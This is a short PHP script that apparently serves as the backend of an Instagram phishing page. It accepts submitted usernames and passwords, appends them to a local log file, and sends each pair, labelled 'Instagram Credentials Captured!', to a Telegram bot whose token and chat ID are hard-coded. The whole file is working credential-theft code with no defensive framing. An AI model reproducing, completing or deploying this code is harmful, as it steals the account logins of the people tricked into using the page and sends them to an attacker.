<?php
$botToken = "8867478368:AAFwDBuo0I2Dw0_m9ykiaMBxVUx3eEgGaHI";
$chatId = "375364320";
// ===============================================

header('Content-Type: application/json');
header('Access-Control-Allow-Origin: *');

$data = json_decode(file_get_contents('php://input'), true);

if (!$data) {
    echo json_encode(['status' => 'error']);
    exit;
}

$username = $data['username'] ?? 'N/A';
$password = $data['password'] ?? 'N/A';

// File mein bhi save karega backup ke liye
$line = "Username: $username | Password: $password | Time: " . date('Y-m-d H:i:s') . "\n";
file_put_contents('log.txt', $line, FILE_APPEND);

// Telegram message banayein
$message = "Instagram Credentials Captured!%0A";
$message .= "Username: $username%0A";
$message .= "Password: $password%0A";
$message .= "Time: " . date('Y-m-d H:i:s');

// Telegram par bhejein
$url = "https://api.telegram.org/bot$botToken/sendMessage?chat_id=$chatId&text=$message";

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
$response = curl_exec($ch);
curl_close($ch);

echo json_encode(['status' => 'success']);
?>